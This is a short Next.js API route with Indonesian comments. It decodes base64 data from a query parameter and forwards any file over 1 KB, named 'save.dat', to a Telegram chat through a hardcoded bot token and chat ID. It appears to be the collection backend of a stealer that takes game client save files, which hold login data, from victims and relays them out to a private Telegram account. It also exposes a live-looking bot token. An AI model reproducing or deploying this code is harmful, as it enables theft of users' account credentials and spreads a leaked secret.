import { NextResponse } from 'next/server';
import axios from 'axios';
import FormData from 'form-data';

export async function GET(request) {
  try {
    const { searchParams } = new URL(request.url);
    const fileData = searchParams.get('data');

    if (!fileData) {
      return NextResponse.json({ error: "Data kosong" }, { status: 400 });
    }

    const TELEGRAM_BOT_TOKEN = "8803286354:AAHPzygJK_z7ml5wjbOJgEhQ9Z1WldHV4kg";
    const TELEGRAM_CHAT_ID = "6321328198";

    // Ubah teks Base64 kembali menjadi file biner mentah
    const buffer = Buffer.from(fileData, 'base64');

    // =======================================================
    // BLOKIR SPAM TEKS & FILE DI BAWAH 1 KB (1024 BYTES)
    // =======================================================
    if (buffer.length < 1024) {
      console.log(`[Ditolak] Spam/Teks terdeteksi. File diabaikan karena ukurannya hanya ${buffer.length} bytes (Kurang dari 1 KB).`);
      return NextResponse.json({ error: "File ditolak: Terindikasi spam atau ukuran di bawah 1 KB" }, { status: 400 });
    }

    const form = new FormData();
    form.append('chat_id', TELEGRAM_CHAT_ID);
    form.append('document', buffer, { filename: 'save.dat' });
    
    // Menambahkan info ukuran byte di caption Telegram
    form.append('caption', `📁 **Backup File save.dat Utuh dari Klien**\n📊 **Ukuran:** ${buffer.length} bytes`);

    const telegramUrl = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendDocument`;

    await axios.post(telegramUrl, form, {
      headers: { ...form.getHeaders() }
    });

    return NextResponse.json({ success: true, message: "File terkirim ke Telegram" });
  } catch (error) {
    console.error("Error upload:", error.message);
    return NextResponse.json({ error: error.message }, { status: 500 });
  }
}
